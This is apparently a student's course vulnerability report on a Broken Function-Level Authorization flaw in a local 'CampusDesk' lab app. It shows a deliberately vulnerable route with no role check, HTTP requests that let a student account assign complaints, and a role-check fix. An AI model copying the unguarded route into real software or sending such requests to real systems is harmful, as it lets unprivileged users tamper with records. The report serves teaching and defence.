# Vulnerability Report: CD-LAB-02 — Broken Function-Level Authorization (BFLA)

> **Vulnerability ID:** `CD-LAB-02`  
> **Course / Assessment:** CIA 3 Web Application Security  
> **Target Environment:** CampusDesk Vulnerability Lab (`http://127.0.0.1:4001`)  
> **Affected Route:** `POST /lab/api/complaints/:id/assign`  
> **Severity:** High  
> **CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L` (Base Score: 7.1)  
> **OWASP Top 10:** API5:2023 — Broken Function Level Authorization (BFLA)  
> **CWE:** CWE-285: Improper Authorization  

---

## 1. Description & Technical Analysis

In an academic institution, grievance assignment is a privileged administrative responsibility reserved exclusively for Heads of Departments (HOD) and System Administrators. `CD-LAB-02` demonstrates Broken Function-Level Authorization where the endpoint checks that the user is authenticated, but fails to verify that the user possesses the `hod` or `admin` role before executing the assignment.

### Vulnerable Code Pattern (`lab/vulnerable/routes/complaints.ts`)
```ts
router.post('/:id/assign', requireLabAuth, (req: Request, res: Response) => {
  const { id } = req.params;
  const { facultyId } = req.body;
  // VULNERABLE: No role check! Students can assign faculty officers.
  db.prepare(`UPDATE complaints SET assigned_to = ?, status = 'assigned' WHERE id = ?`)
    .run(facultyId, id);
  res.json({ success: true, newStatus: 'assigned' });
});
```

---

## 2. Controlled Proof-of-Concept & Reproduction

### Prerequisites
- Lab server running on `http://127.0.0.1:4001`.
- Authenticated session as synthetic user **Student 1** (`student1@campus.edu`).

### Reproduction Steps
1. Log into Lab as Student 1:
   ```http
   POST /lab/api/auth/login HTTP/1.1
   Host: 127.0.0.1:4001
   Content-Type: application/json

   {"email":"student1@campus.edu","password":"LabPassword123!"}
   ```
2. Send assignment request to unassigned ticket (`11111111-1111-4111-8111-000000000003`):
   ```http
   POST /lab/api/complaints/11111111-1111-4111-8111-000000000003/assign HTTP/1.1
   Host: 127.0.0.1:4001
   Cookie: campusdesk_lab_session=<STUDENT_1_TOKEN>
   Content-Type: application/json

   {"facultyId":"d1d2d3d4-3333-4333-8333-000000000001"}
   ```

### Observed Vulnerable Result
```json
HTTP/1.1 200 OK
Content-Type: application/json

{
  "success": true,
  "vulnerability": "CD-LAB-02: BFLA - Privileged assignment executed without HOD/Admin role authorization",
  "complaintId": "11111111-1111-4111-8111-000000000003",
  "newStatus": "assigned"
}
```

---

## 3. Security Impact

- **Integrity:** High. Unauthorized modification of institutional workflow state. Students can reassign investigations away from legitimate officers or overload specific faculty members.
- **Workflow Tampering:** Bypasses departmental triage policies and disrupts grievance resolution queues.

---

## 4. Remediation & Secure Architecture

In Secure Mode (`apps/api/src/modules/complaints/routes.ts`):
1. The route applies `createRequireRolesMiddleware(db, now, 'hod')`.
2. The middleware inspects the session user's role on the server:
   ```ts
   if (req.user.role !== 'hod' && req.user.role !== 'admin') {
     return res.status(403).json({ error: { code: 'FORBIDDEN', message: 'HOD role required.' } });
   }
   ```
3. Furthermore, the service verifies that both the complaint and the assigned faculty member belong to the HOD's authorized department (`department_id` match).

---

## 5. Evidence Reference

- Screenshot: [lab/evidence/screenshots/lab-03-bfla.png](file:///D:/University/8%20sem/web%20application%20security/CIA/WebApp/lab/evidence/screenshots/lab-03-bfla.png)
- Automated Test: `lab/tests/lab-vulnerabilities.test.ts` (Test Case: `LAB-02`)
